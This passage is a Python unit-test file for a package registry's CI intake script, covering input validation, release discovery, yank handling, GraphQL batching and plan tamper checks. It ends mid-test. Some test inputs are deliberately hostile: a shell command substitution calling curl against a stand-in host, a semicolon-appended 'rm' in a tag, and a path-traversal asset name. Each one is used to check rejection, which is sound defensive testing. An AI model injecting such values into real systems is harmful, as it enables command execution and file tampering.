#!/usr/bin/env python3
"""Unit tests for ci/intake.py (standard library only; run with `python3 -I ci/intake_test.py`)."""

from __future__ import annotations

import hashlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path

sys.dont_write_bytecode = True
sys.path.insert(0, str(Path(__file__).resolve().parent))
import intake  # noqa: E402

SHA = "a" * 64
NOW = intake.parse_time("2026-12-22T00:00:00Z")
DAY = 86_400


def make_index(root: Path) -> Path:
    feed = root / "feed"
    (feed / "root").mkdir(parents=True)
    (feed / "registry.json").write_text("{}\n")
    (feed / "root" / "1.root.json").write_text(json.dumps({"owners": {}}))
    (root / "registrations").mkdir()
    (root / "rejections").mkdir()
    (root / "yanks").mkdir()
    return root


def registration(name: str, repo: str = "acme/pkg", at: str = "2026-12-01T00:00:00Z") -> bytes:
    return intake.canonical_json(
        {
            "type": "trout.registration.v1",
            "format": 1,
            "name": name,
            "repository": repo,
            "workflow": ".github/workflows/publish.yml",
            "registered_at": at,
        }
    )


def owner(repo: str, not_before: str = "2026-01-01T00:00:00Z", not_after: str | None = None) -> dict:
    return {
        "kind": "uri",
        "identity": f"https://github.com/{repo}/.github/workflows/publish.yml@refs/tags/v*",
        "issuer": intake.GITHUB_ISSUER,
        "not_before": not_before,
        "not_after": not_after,
    }


class Validation(unittest.TestCase):
    def test_names(self):
        for ok in ["a", "trout-hello", "x1", "a" * 64]:
            self.assertTrue(intake.valid_name(ok), ok)
        for bad in ["", "A", "1a", "a-", "a--b", "a_b", "a.b", "a" * 65, "é", "a\n", None]:
            self.assertFalse(intake.valid_name(bad), repr(bad))

    def test_repositories(self):
        self.assertTrue(intake.valid_repository("petal-labs/trout-hello"))
        self.assertTrue(intake.valid_repository("Owner/Repo.name_x"))
        for bad in ["a", "a/", "/b", "a/b/c", "a/..", "a/.", "a b/c", "a/b;c", "a/b\n", "-" * 40 + "/b"]:
            self.assertFalse(intake.valid_repository(bad), repr(bad))

    def test_versions(self):
        for ok in ["0.1.0", "1.2.3-rc.1", "10.0.0-alpha-1", "1.0.0-0a"]:
            self.assertTrue(intake.valid_version(ok), ok)
        for bad in ["v1.0.0", "01.0.0", "1.0", "1.0.0+build", "1.0.0-01", "1.0.0-", "1.0.0-a..b", "１.0.0"]:
            self.assertFalse(intake.valid_version(bad), repr(bad))

    def test_workflows(self):
        self.assertTrue(intake.valid_workflow(".github/workflows/publish.yml"))
        self.assertTrue(intake.valid_workflow(".github/workflows/release.yaml"))
        for bad in [".github/workflows/.x.yml", ".github/workflows/a/b.yml", "publish.yml", ".github/workflows/a.yml\n"]:
            self.assertFalse(intake.valid_workflow(bad), repr(bad))

    def test_text(self):
        self.assertTrue(intake.valid_text("wrong results for empty input"))
        self.assertTrue(intake.valid_text("café"))
        for bad in ["", "a\nb", "a\x1bb", "a\x85b", "x" * 1001, None]:
            self.assertFalse(intake.valid_text(bad), repr(bad))

    def test_deep_json_is_a_value_error(self):
        with self.assertRaises(ValueError):
            intake.loads("[" * 100_000 + "]" * 100_000)
        # Just past the cap is refused even where the parser itself would accept it.
        depth = intake.MAX_JSON_DEPTH + 1
        with self.assertRaises(ValueError):
            intake.loads("[" * depth + "]" * depth)
        with self.assertRaises(ValueError):
            intake.loads('{"a":' * depth + "1" + "}" * depth)
        ok = intake.MAX_JSON_DEPTH
        self.assertEqual(intake.json_depth(intake.loads("[" * ok + "]" * ok)), ok)
        self.assertEqual(intake.json_depth(intake.loads('{"a": [1, {"b": 2}]}')), 3)

    def test_index_path(self):
        self.assertEqual(intake.index_path("a"), "index/1/a.json")
        self.assertEqual(intake.index_path("ab"), "index/2/ab.json")
        self.assertEqual(intake.index_path("abc"), "index/3/a/abc.json")
        self.assertEqual(intake.index_path("trout-http"), "index/tr/ou/trout-http.json")

    def test_canonical_json(self):
        got = intake.canonical_json([{"b": "x\"\\\n\x01é\x7f", "a": 1}])
        self.assertEqual(got, '[{"a":1,"b":"x\\"\\\\\\n\\u0001é\x7f"}]\n'.encode())

    def test_sanitize_comment(self):
        out = intake.sanitize_comment("```\n@everyone <b>é\x1b")
        self.assertNotIn("`", out)
        self.assertNotIn("@", out)
        self.assertNotIn("<", out)
        self.assertTrue(all(c == "\n" or " " <= c <= "~" for c in out))

    def test_sanitize_line(self):
        self.assertEqual(intake.sanitize_line("a\n::error::b"), "a ::error::b")


class IssueForm(unittest.TestCase):
    BODY = "### Package name\n\ntrout-hello\n\n### Repository\n\npetal-labs/trout-hello\n\n### Workflow file\n\n.github/workflows/publish.yml\n"

    def test_parses(self):
        self.assertEqual(
            intake.parse_issue_body(self.BODY),
            {"name": "trout-hello", "repository": "petal-labs/trout-hello", "workflow": ".github/workflows/publish.yml"},
        )

    def test_url_and_default_workflow(self):
        body = self.BODY.replace("petal-labs/trout-hello", "https://github.com/petal-labs/trout-hello/")
        body = body.replace(".github/workflows/publish.yml", "_No response_")
        v = intake.parse_issue_body(body)
        self.assertEqual(v["repository"], "petal-labs/trout-hello")
        self.assertEqual(v["workflow"], ".github/workflows/publish.yml")

    def test_rejects_without_echo(self):
        hostile = "x`$(curl evil)`@everyone"
        for body in [
            self.BODY.replace("trout-hello\n\n### Repository", hostile + "\n\n### Repository"),
            self.BODY.replace("petal-labs/trout-hello", hostile),
            self.BODY.replace(".github/workflows/publish.yml", hostile),
            self.BODY + "### Package name\n\nother\n",
            self.BODY.replace("trout-hello\n\n### Repository", "a\nb\n\n### Repository"),
            "x" * (70 << 10),
        ]:
            with self.assertRaises(ValueError) as ctx:
                intake.parse_issue_body(body)
            self.assertNotIn("curl", str(ctx.exception))


TROUT_STUB = """#!/bin/sh
[ "$1 $2 $3" = "registry yanks --file" ] || exit 2
if grep -q INVALID "$4"; then echo "error: invalid yank file" >&2; exit 1; fi
cat "$4"
"""


def make_trout(d: Path) -> str:
    path = d / "trout"
    path.write_text(TROUT_STUB)
    path.chmod(0o755)
    return str(path)


def yank_doc(**entries: str) -> str:
    return json.dumps([{"version": v.lstrip("v").replace("_", "."), "reason": r} for v, r in entries.items()])


def versions(**state) -> dict:
    """versions(v0_1_0=None) is listed and not yanked; a string is a yank reason."""
    return {k[1:].replace("_", "."): {"yanked": r is not None, "yank_reason": r} for k, r in state.items()}


def strip_keys(changes: list[dict]) -> list[dict]:
    return [{k: v for k, v in c.items() if k != "key"} for c in changes]


class Patch:
    """Replaces module attributes of `intake` for the duration of a with block."""

    def __init__(self, **attrs):
        self.attrs = attrs
        self.saved = {}

    def __enter__(self):
        for k, v in self.attrs.items():
            self.saved[k] = getattr(intake, k)
            setattr(intake, k, v)
        return self

    def __exit__(self, *exc):
        for k, v in self.saved.items():
            setattr(intake, k, v)


class Yanks(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        self.trout = make_trout(self.dir)

    def tearDown(self):
        self.tmp.cleanup()

    def file(self, name: str, text: str) -> str:
        path = self.dir / name
        path.write_text(text)
        return str(path)

    def changes(self, y: dict, trout: str | None = "default", keep_key: bool = False) -> list[dict]:
        with redirect_stderr(io.StringIO()) as err:
            out = intake.yank_changes("pkg", y, self.trout if trout == "default" else trout)
        self.err = err.getvalue()
        return out if keep_key else strip_keys(out)

    def test_yank_and_unyank_from_the_owner_file(self):
        y = {"versions": versions(v0_1_0=None, v0_2_0="old", v0_3_0="same"),
             "owner_state": "present", "operator_file": None,
             "owner_file": self.file("o.toml", yank_doc(v0_1_0="broken", v0_3_0="same", v9_9_9="unknown"))}
        self.assertEqual(self.changes(y), [
            {"kind": "yank", "name": "pkg", "version": "0.1.0", "reason": "broken"},
            {"kind": "unyank", "name": "pkg", "version": "0.2.0"},
        ])

    def test_reason_change_is_a_yank(self):
        y = {"versions": versions(v0_1_0="old"), "owner_state": "present", "operator_file": None,
             "owner_file": self.file("o.toml", yank_doc(v0_1_0="new"))}
        self.assertEqual(self.changes(y), [{"kind": "yank", "name": "pkg", "version": "0.1.0", "reason": "new"}])

    def test_absent_file_unyanks_but_unreadable_or_invalid_files_do_not(self):
        base = {"versions": versions(v0_1_0="old"), "operator_file": None, "owner_file": None}
        self.assertEqual(self.changes({**base, "owner_state": "absent"}),
                         [{"kind": "unyank", "name": "pkg", "version": "0.1.0"}])
        self.assertEqual(self.changes({**base, "owner_state": "error"}), [])
        self.assertEqual(self.changes({**base, "owner_state": "none"}), [])
        invalid = {**base, "owner_state": "present", "owner_file": self.file("o.toml", "INVALID")}
        self.assertEqual(self.changes(invalid), [])
        self.assertIn(".trout/yanks.toml is invalid", self.err)
        # Without trout nothing is validated, so nothing changes.
        valid = {**base, "owner_state": "present", "owner_file": self.file("v.toml", "[]")}
        self.assertEqual(self.changes(valid, trout=None), [])

    def test_operator_yank_wins_and_is_never_unyanked(self):
        y = {"versions": versions(v0_1_0=None, v0_2_0="security"), "owner_state": "absent", "owner_file": None,
             "operator_file": self.file("op.toml", yank_doc(v0_1_0="operator", v0_2_0="security"))}
        self.assertEqual(self.changes(y), [{"kind": "yank", "name": "pkg", "version": "0.1.0", "reason": "operator"}])
        y["owner_state"] = "present"
        y["owner_file"] = self.file("o.toml", yank_doc(v0_1_0="owner"))
        self.assertEqual(self.changes(y), [{"kind": "yank", "name": "pkg", "version": "0.1.0", "reason": "operator"}])
        y["operator_file"] = self.file("bad.toml", "INVALID")
        self.assertEqual(self.changes(y), [])
        self.assertIn("is invalid; yanks unchanged", self.err)

    def test_per_package_cap(self):
        many = {f"v1_0_{i}": None for i in range(30)}
        y = {"versions": versions(**many), "owner_state": "present", "operator_file": None,
             "owner_file": self.file("o.toml", yank_doc(**{k[1:]: "r" for k in many}))}
        self.assertEqual(len(self.changes(y)), intake.MAX_YANKS_PER_PACKAGE)

    def test_blocked_state_is_skipped_until_the_file_changes(self):
        y = {"versions": versions(v0_1_0=None), "owner_state": "present", "operator_file": None,
             "owner_file": self.file("o.toml", yank_doc(v0_1_0="broken"))}
        changes = self.changes(y, keep_key=True)
        key = changes[0]["key"]
        self.assertTrue(intake.valid_sha256(key))
        self.assertEqual(self.changes({**y, "blocked": key}), [])
        self.assertIn("refused 3 times", self.err)
        y["owner_file"] = self.file("o2.toml", yank_doc(v0_1_0="other reason"))
        self.assertEqual(len(self.changes({**y, "blocked": key})), 1)

    def test_trout_output_is_checked(self):
        bad = self.file("weird.toml", json.dumps([{"version": "1.0", "reason": "x"}]))
        self.assertIsNone(intake.trout_yanks(self.trout, bad))
        bad = self.file("weird2.toml", json.dumps([{"version": "1.0.0", "reason": "a\nb"}]))
        self.assertIsNone(intake.trout_yanks(self.trout, bad))
        self.assertIsNone(intake.trout_yanks(str(self.dir / "missing"), bad))


RECORD = b'{"record":1}\n'
DIGEST = hashlib.sha256(RECORD).hexdigest()
UPDATED = "2026-12-01T00:00:00Z"


def asset_key(name: str, version: str) -> str:
    return f"RA_{name.replace('-', '_')}_{version.replace('.', '_')}@{UPDATED}"


def release(version: str, created: str = "2026-12-01T00:00:00Z", *, draft: bool = False, name: str = "pkg",
            archive: int = 10, assets: bool = True, tag: str | None = None) -> dict:
    def asset(ext, size):
        return {"id": f"RA_{name.replace('-', '_')}_{version.replace('.', '_')}{'' if ext == 'record.json' else '_' + ext.replace('.', '_')}",
                "name": f"{name}-{version}.{ext}", "size": size, "updatedAt": UPDATED}
    nodes = [asset("tar", archive), asset("record.json", len(RECORD)), asset("sigstore.json", 3)] if assets else []
    return {"tagName": tag or f"v{version}", "isDraft": draft, "createdAt": created, "releaseAssets": {"nodes": nodes}}


def node(*releases: dict, yanks: int | None = None, blob: dict | None = None) -> dict:
    """A repository node; `yanks` is the byte size of a present .trout/yanks.toml."""
    out = {"nameWithOwner": "x/y", "isPrivate": False, "releases": {"nodes": list(releases)}, "yanks": None}
    if yanks is not None:
        out["yanks"] = {"__typename": "Blob", "byteSize": yanks, "isBinary": False, "isTruncated": False}
    if blob is not None:
        out["yanks"] = blob
    return out


def record_get(url, limit, **kw):
    if not url.startswith("https://github.com/") or limit != intake.MAX_RECORD:
        raise AssertionError(url)
    return RECORD


def reject(index: Path, name: str, version: str, **doc) -> None:
    (index / "rejections" / name).mkdir(parents=True, exist_ok=True)
    (index / "rejections" / name / f"{version}.json").write_text(json.dumps(doc))


class Discover(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.index = make_index(Path(self.tmp.name) / "index")
        self.state = Path(self.tmp.name) / "state"
        self.state.mkdir()
        self.gets = []

    def tearDown(self):
        self.tmp.cleanup()

    def package(self, name="pkg", repos=("acme/pkg",), nodes=None, listed=False, versions=None,
                get=None, yank_text=lambda repo: "[]"):
        pkg = {"repos": list(repos), "listed": listed, "versions": versions or {}}

        def counting_get(url, limit, **kw):
            self.gets.append(url)
            return (get or record_get)(url, limit, **kw)

        with Patch(http_get=counting_get, fetch_yank_text=yank_text), redirect_stderr(io.StringIO()) as err:
            found, yanks, failures = intake.discover_package(self.index, self.state, name, pkg, nodes)
        self.err = err.getvalue()
        self.failures = failures
        return found, yanks

    def test_active_repositories(self):
        auths = [
            owner("acme/one"),
            owner("acme/closed", not_after="2026-06-01T00:00:00Z"),
            owner("acme/future", not_before="2027-06-01T00:00:00Z"),
            {**owner("acme/other-issuer"), "issuer": "https://example.com"},
            {"kind": "email", "identity": "a@b.c", "issuer": intake.GITHUB_ISSUER, "not_before": "2026-01-01T00:00:00Z", "not_after": None},
            {**owner("acme/x"), "identity": "https://github.com/acme/x/.github/workflows/p.yml@refs/heads/main"},
            {**owner("acme/y"), "identity": ["not", "a", "string"]},
        ]
        self.assertEqual(intake.active_repositories(auths, NOW), ["acme/one"])

    def test_release_assets(self):
        assets = release("0.1.0")["releaseAssets"]["nodes"] + [{"name": "../../evil", "size": 1}]
        got = intake.release_assets(assets, "pkg", "0.1.0")
        self.assertEqual({k: v["size"] for k, v in got.items()}, {"record": len(RECORD), "bundle": 3, "archive": 10})
        self.assertEqual(got["record"]["key"], asset_key("pkg", "0.1.0"))
        self.assertIsNone(intake.release_assets(assets[1:], "pkg", "0.1.0"))
        self.assertIsNone(intake.release_assets("nope", "pkg", "0.1.0"))
        bad_id = [{**a, "id": "x y"} for a in assets[:3]]
        self.assertIsNone(intake.release_assets(bad_id, "pkg", "0.1.0")["record"]["key"])

    def test_new_releases_oldest_first_capped_per_package(self):
        nodes = {"acme/pkg": node(
            release("0.5.0", "2026-12-05T00:00:00Z"),
            release("0.1.0", "2026-12-01T00:00:00Z"),
            release("0.2.0", "2026-12-01T00:00:00Z", archive=intake.MAX_ARCHIVE + 1),
            release("0.3.0", draft=True),
            release("0.0.1"),
            release("0.4.0", assets=False),
            release("1.0.0", tag="release-1"),
            release("1.0.0", tag="v1.0.0;rm"),
            release("0.6.0", "2026-12-02T00:00:00Z"),
        )}
        found, yanks = self.package(nodes=nodes, versions={"0.0.1": {"yanked": False, "yank_reason": None}})
        self.assertIsNone(yanks)
        self.assertEqual([c["version"] for c in found], ["0.1.0", "0.6.0"])
        c = found[0]
        self.assertEqual(c["id"], f"pkg@0.1.0 acme/pkg {DIGEST}")
        self.assertEqual(c["record_sha256"], DIGEST)
        self.assertEqual(c["record_asset"], asset_key("pkg", "0.1.0"))
        self.assertIn("archive size out of bounds", self.err)

    def test_rejected_bytes_are_skipped_new_bytes_retried(self):
        nodes = {"acme/pkg": node(release("0.1.0"))}
        reject(self.index, "pkg", "0.1.0", record_sha256=DIGEST)
        self.assertEqual(self.package(nodes=nodes)[0], [])
        reject(self.index, "pkg", "0.1.0", record_sha256=SHA)
        self.assertEqual(len(self.package(nodes=nodes)[0]), 1)

    def test_rejected_assets_cost_no_fetch_budget(self):
        # Seven old rejected releases and one new valid release: the new one is found.
        old = [release(f"0.{i}.0", f"2026-11-0{i + 1}T00:00:00Z") for i in range(7)]
        for i in range(7):
            reject(self.index, "pkg", f"0.{i}.0", record_asset=asset_key("pkg", f"0.{i}.0"), record_sha256=None)
        nodes = {"acme/pkg": node(*old, release("1.0.0", "2026-12-20T00:00:00Z"))}
        found, _ = self.package(nodes=nodes)
        self.assertEqual([c["version"] for c in found], ["1.0.0"])
        self.assertEqual(len(self.gets), 1)
        # A replaced asset (new id or update time) is fetched again.
        reject(self.index, "pkg", "0.0.0", record_asset="RA_other@" + UPDATED)
        found, _ = self.package(nodes=nodes)
        self.assertEqual([c["version"] for c in found], ["0.0.0", "1.0.0"])

    def test_download_failures_are_reported(self):
        def failing(url, limit, **kw):
            raise intake.NotFound(url)

        found, _ = self.package(nodes={"acme/pkg": node(release("0.1.0"))}, get=failing)
        self.assertEqual(found, [])
        self.assertEqual(self.failures, [{"name": "pkg", "version": "0.1.0", "tag": "v0.1.0",
                                          "repository": "acme/pkg", "record_asset": asset_key("pkg", "0.1.0")}])

    def test_conflicting_repositories_skip_the_package(self):
        nodes = {"acme/a": node(release("0.1.0")), "acme/b": node(release("0.1.0"))}
        found, _ = self.package(repos=("acme/a", "acme/b"), nodes=nodes)
        self.assertEqual(found, [])
        self.assertIn("several repositories", self.err)
        nodes["acme/b"] = node(release("0.2.0"))
        found, _ = self.package(repos=("acme/a", "acme/b"), nodes=nodes)
        self.assertEqual(sorted(c["repository"] for c in found), ["acme/a", "acme/b"])

    def test_unreachable_repository_is_logged(self):
        found, _ = self.package(nodes={"acme/pkg": None})
        self.assertEqual(found, [])
        self.assertIn("not found or not public", self.err)

    def test_yank_files_of_listed_packages(self):
        listed = {"0.1.0": {"yanked": False, "yank_reason": None}}
        asked = []
        _, y = self.package(nodes={"acme/pkg": node(yanks=2)}, listed=True, versions=listed,
                            yank_text=lambda repo: asked.append(repo) or "[]")
        self.assertEqual(asked, ["acme/pkg"])
        self.assertEqual(y["owner_state"], "present")
        self.assertEqual(Path(y["owner_file"]).read_text(), "[]")
        self.assertIsNone(y["operator_file"])
        self.assertIsNone(y["blocked"])
        _, y = self.package(nodes={"acme/pkg": node(yanks=2)}, listed=True, versions=listed, yank_text=lambda r: None)
        self.assertEqual(y["owner_state"], "error")
        _, y = self.package(nodes={"acme/pkg": node()}, listed=True, versions=listed)
        self.assertEqual(y["owner_state"], "absent")
        # Too large: the text is never requested.
        asked.clear()
        _, y = self.package(nodes={"acme/pkg": node(yanks=intake.MAX_YANKS + 1)}, listed=True, versions=listed,
                            yank_text=lambda repo: asked.append(repo) or "[]")
        self.assertEqual((y["owner_state"], asked), ("error", []))
        _, y = self.package(nodes={"acme/pkg": node(blob={"__typename": "Tree"})}, listed=True, versions=listed)
        self.assertEqual(y["owner_state"], "error")
        _, y = self.package(nodes={"acme/pkg": None}, listed=True, versions=listed)
        self.assertEqual(y["owner_state"], "none")
        (self.index / "yanks" / "pkg.toml").write_text("[]")
        (self.index / "rejections" / "pkg").mkdir(parents=True, exist_ok=True)
        (self.index / "rejections" / "pkg" / "yanks.json").write_text(json.dumps({"key": SHA, "errors": 3}))
        _, y = self.package(repos=("acme/a", "acme/b"), nodes={"acme/a": node(), "acme/b": node()},
                            listed=True, versions=listed)
        self.assertEqual(y["owner_state"], "none")
        self.assertTrue(y["operator_file"].endswith("pkg.toml"))
        self.assertEqual(y["blocked"], SHA)

    def test_require_feed(self):
        with tempfile.TemporaryDirectory() as d:
            with self.assertRaises(intake.Fatal) as ctx:
                intake.require_feed(Path(d))
            self.assertIn("not initialized", str(ctx.exception))


class DiscoverFetch(unittest.TestCase):
    def run_fetch(self, index: Path, fetch) -> tuple[dict, str, str]:
        state = index.parent / "state"
        out_file = index.parent / "out.txt"
        os.environ["GITHUB_OUTPUT"] = str(out_file)
        args = type("A", (), {"index": str(index), "state": str(state), "now": str(NOW)})()
        try:
            with Patch(fetch_repositories=fetch, http_get=record_get), redirect_stderr(io.StringIO()) as err:
                intake.cmd_discover_fetch(args)
        finally:
            del os.environ["GITHUB_OUTPUT"]
        return json.loads((state / "state.json").read_text()), out_file.read_text(), err.getvalue()

    def test_isolation_caps_and_order(self):
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d) / "index")
            names = [f"p{i}" for i in range(10)]
            for n in names:
                (index / "registrations" / f"{n}.json").write_bytes(registration(n, repo=f"acme/{n}"))
            (index / "registrations" / "broken.json").write_bytes(registration("broken", repo="acme/broken"))

            def fetch(repos):
                self.assertEqual(repos, sorted(repos))
                out = {}
                for i, n in enumerate(names):
                    out[f"acme/{n}"] = node(
                        release("1.0.0", f"2026-12-{10 + i:02d}T00:00:00Z", name=n),
                        release("1.1.0", f"2026-12-{10 + i:02d}T01:00:00Z", name=n),
                        release("1.2.0", "2026-12-01T00:00:00Z", name=n),
                    )
                out["acme/broken"] = {"isPrivate": False, "releases": "boom", "yanks": None}
                return out

            state, outputs, err = self.run_fetch(index, fetch)
            cands = state["candidates"]
            self.assertEqual(len(cands), intake.MAX_CANDIDATES)
            self.assertEqual([c["created_at"] for c in cands], sorted(c["created_at"] for c in cands))
            per_name = {}
            for c in cands:
                per_name[c["name"]] = per_name.get(c["name"], 0) + 1
            self.assertLessEqual(max(per_name.values()), intake.MAX_PER_PACKAGE)
            self.assertIn("broken: skipped this run (AttributeError)", err)
            self.assertIn("need_trout=false", outputs)
            self.assertEqual(state["failures"], [])

    def test_rate_limit_stops_the_run(self):
        with tempfile.TemporaryDirectory() as d:
            index = make_index(Path(d) / "index")
            (index / "registrations" / "pkg.json").write_bytes(registration("pkg"))

            def fetch(repos):
                raise intake.RateLimited("HTTP 403")

            with self.assertRaises(intake.Fatal) as ctx:
                self.run_fetch(index, fetch)
            self.assertIn("rate limit", str(ctx.exception))


class Batching(unittest.TestCase):
    """fake GraphQL: `bad` repositories make the whole request fail, `errs` maps a
    repository to an error tied to its alias, `private` repositories are private."""

    def fake(self, bad=(), errs=None, private=(), unattributed=()):
        self.calls = []

        def graphql(query, variables):
            batch = [f"{variables[f'o{i}']}/{variables[f'n{i}']}" for i in range(len(variables) // 2)]
            self.calls.append(batch)
            if any(r in bad for r in batch):
                raise intake.GraphQLFailure("HTTP 502")
            data, errors = {}, []
            for i, repo in enumerate(batch):
                if repo in unattributed:
                    errors.append({"type": "INTERNAL", "path": ["somewhere"]})
                if (errs or {}).get(repo):
                    errors.append({"type": errs[repo], "path": [f"r{i}", "releases"]})
                    data[f"r{i}"] = None
                else:
                    data[f"r{i}"] = {**node(), "isPrivate": repo in private}
            return data, errors
        return graphql

    def test_batches_of_25(self):
        repos = [f"acme/r{i}" for i in range(30)]
        with Patch(graphql=self.fake(private={"acme/r3"})):
            out = intake.fetch_repositories(repos)
        self.assertEqual([len(c) for c in self.calls], [25, 5])
        self.assertIsNone(out["acme/r3"])
        self.assertIsNotNone(out["acme/r5"])

    def test_failing_batch_is_split_down_to_the_bad_repository(self):
        repos = [f"acme/r{i}" for i in range(25)]
        with Patch(graphql=self.fake(bad={"acme/r7"})), redirect_stderr(io.StringIO()) as err:
            out = intake.fetch_repositories(repos)
        self.assertEqual([r for r, n in out.items() if n is None], ["acme/r7"])
        self.assertEqual(len(out), 25)
        self.assertIn(["acme/r7"], self.calls)
        self.assertIn("acme/r7: cannot read the repository", err.getvalue())

    def test_errors_are_attributed_by_path(self):
        repos = [f"acme/r{i}" for i in range(5)]
        with Patch(graphql=self.fake(errs={"acme/r1": "NOT_FOUND", "acme/r2": "FORBIDDEN"})), \
                redirect_stderr(io.StringIO()) as err:
            out = intake.fetch_repositories(repos)
        self.assertEqual(len(self.calls), 1)
        self.assertEqual(sorted(r for r, n in out.items() if n is None), ["acme/r1", "acme/r2"])
        self.assertIn("acme/r2: GraphQL error FORBIDDEN", err.getvalue())
        self.assertNotIn("acme/r1", err.getvalue())

    def test_unattributed_errors_split_the_batch(self):
        repos = [f"acme/r{i}" for i in range(4)]
        with Patch(graphql=self.fake(unattributed={"acme/r2"})), redirect_stderr(io.StringIO()):
            out = intake.fetch_repositories(repos)
        self.assertEqual([r for r, n in out.items() if n is None], ["acme/r2"])

    def test_graphql_errors(self):
        def answer(doc):
            return lambda *a, **kw: json.dumps(doc).encode()

        with Patch(http_request=answer({"data": {"r0": None}, "errors": [{"type": "NOT_FOUND", "path": ["r0"]}]})):
            self.assertEqual(intake.graphql("q", {}), ({"r0": None}, [{"type": "NOT_FOUND", "path": ["r0"]}]))
        with Patch(http_request=answer({"errors": [{"type": "RATE_LIMITED"}]})):
            with self.assertRaises(intake.RateLimited):
                intake.graphql("q", {})
        for doc in ({"errors": [{"type": "FORBIDDEN"}]}, {"data": {}, "errors": ["x"]}, []):
            with Patch(http_request=answer(doc)):
                with self.assertRaises(intake.GraphQLFailure):
                    intake.graphql("q", {})

    def test_yank_text_is_fetched_per_repository_and_bounded(self):
        def answer(obj, errors=()):
            return lambda q, v: ({"repository": {"object": obj}}, list(errors))

        blob = {"__typename": "Blob", "byteSize": 2, "isBinary": False, "isTruncated": False, "text": "[]"}
        with Patch(graphql=answer(blob)):
            self.assertEqual(intake.fetch_yank_text("acme/pkg"), "[]")
        for bad in ({**blob, "isTruncated": True}, {**blob, "byteSize": intake.MAX_YANKS + 1},
                    {**blob, "text": "x" * (intake.MAX_YANKS + 1)}, {**blob, "isBinary": True}, None):
            with Patch(graphql=answer(bad)):
                self.assertIsNone(intake.fetch_yank_text("acme/pkg"))
        with Patch(graphql=answer(blob, [{"type": "X"}])):
            self.assertIsNone(intake.fetch_yank_text("acme/pkg"))

    def test_http_403_is_a_rate_limit(self):
        import urllib.error

        class Opener:
            def open(self, req, timeout):
                raise urllib.error.HTTPError(req.full_url, 403, "rate limited", {}, None)

        with Patch(_OPENER=Opener()):
            with self.assertRaises(intake.RateLimited):
                intake.http_get(f"{intake.API}/graphql", 10, api=True)
            with self.assertRaises(intake.Fatal):
                intake.http_get("https://github.com/a/b/releases/download/v1.0.0/x", 10)


def short(cid: str) -> str:
    return hashlib.sha256(cid.encode()).hexdigest()[:16]


GOOD = {"id": f"pkg@0.1.0 acme/pkg {SHA}", "short_id": short(f"pkg@0.1.0 acme/pkg {SHA}"),
        "name": "pkg", "version": "0.1.0", "tag": "v0.1.0",
        "repository": "acme/pkg", "record_sha256": SHA, "record_asset": "RA_x@" + UPDATED}


def write_plan(d: Path, plan: dict) -> tuple[str, str]:
    data = intake.canonical_json(plan)
    path = d / "plan.json"
    path.write_bytes(data)
    return str(path), hashlib.sha256(data).hexdigest()


class Plan(unittest.TestCase):
    def test_plan_file_and_outputs(self):
        with tempfile.TemporaryDirectory() as d:
            d = Path(d)
            trout = make_trout(d)
            state = d / "state"
            state.mkdir()
            cands = [{**GOOD, "created_at": "2026-12-01T00:00:00Z"}]
            failures = [{"name": "bad", "version": "1.0.0", "tag": "v1.0.0", "repository": "acme/bad",
                         "record_asset": "RA_b@" + UPDATED}]
            yanks = {}
            for n in ("a", "b", "c"):
                f = d / f"{n}.toml"
                f.write_text(yank_doc(**{f"1_0_{i}": "r" for i in range(25)}))
                yanks[n] = {"versions": versions(**{f"v1_0_{i}": None for i in range(25)}),
                            "owner_state": "present", "owner_file": str(f), "operator_file": None, "blocked": None}
            (state / "state.json").write_bytes(intake.canonical_json({"candidates": cands, "failures": failures, "yanks": yanks}))
            plan = d / "plan" / "plan.json"  # the workflow's directory does not exist yet
            out_file = d / "out.txt"
            os.environ["GITHUB_OUTPUT"] = str(out_file)
            args = type("A", (), {"state": str(state), "out": str(plan), "trout": trout})()
            try:
                with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                    intake.cmd_discover_plan(args)
            finally:
                del os.environ["GITHUB_OUTPUT"]
            doc = json.loads(plan.read_text())
            self.assertEqual(len(doc["yanks"]), intake.MAX_YANKS_PER_RUN)
            self.assertNotIn("created_at", doc["candidates"][0])
            self.assertEqual(doc["failures"], failures)
            outputs = dict(line.split("=", 1) for line in out_file.read_text().splitlines())
            self.assertEqual(outputs["plan_sha256"], hashlib.sha256(plan.read_bytes()).hexdigest())
            self.assertEqual(outputs["count"], "1")
            self.assertEqual(outputs["yank_count"], "50")
            self.assertEqual(outputs["failure_count"], "1")
            leg = json.loads(outputs["matrix"])["include"][0]
            self.assertEqual(leg["id"], cands[0]["id"])
            self.assertEqual(leg["short_id"], short(cands[0]["id"]))
            self.assertEqual(len(leg["short_id"]), 16)
            intake.read_plan(str(plan), outputs["plan_sha256"])
            with self.assertRaises(intake.Fatal):
                intake.read_plan(str(plan), "0" * 64)

    def test_validate_plan_rejects_tampering(self):
        intake.validate_plan({"candidates": [GOOD], "failures": [], "yanks": []})
        for change in [{"tag": "v0.2.0"}, {"id": f"pkg@0.1.0 acme/other {SHA}"}, {"repository": "a/b c"},
                       {"name": "A"}, {"record_sha256": "z" * 64}, {"extra": 1}, {"record_asset": "x"},
                       {"short_id": "0" * 16}, {"short_id": short(GOOD["id"]).upper()}]:
            with self.assertRaises(intake.Fatal):
                intake.validate_plan({"candidates": [{**GOOD, **change}], "failures": [], "yanks": []})
        with self.assertRaises(intake.Fatal):
            intake.validate_plan({"candidates": [GOOD, GOOD], "failures": [], "yanks": []})
        other_repo = {**GOOD, "repository": "acme/b", "id": f"pkg@0.1.0 acme/b {SHA}"}
        with self.assertRaises(intake.Fatal):
            intake.validate_plan({"candidates": [GOOD, other_repo], "failures": [], "yanks": []})
        for y in [{"kind": "yank", "name": "pkg", "version": "0.1.0", "reason": "a\nb", "key": SHA},
                  {"kind": "delete", "name": "pkg", "version": "0.1.0", "key": SHA},
                  {"kind": "unyank", "name": "pkg", "version": "0.1.0"}]:
            with self.assertRaises(intake.Fatal):
                intake.validate_plan({"candidates": [], "failures": [], "yanks": [y]})
        with self.assertRaises(intake.Fatal):
            intake.validate_plan({"candidates": [], "failures": [{**GOOD}], "yanks": []})

    def test_short_id_collisions_drop_the_later_candidate(self):
        other_id = f"pkg2@0.1.0 acme/pkg2 {SHA}"
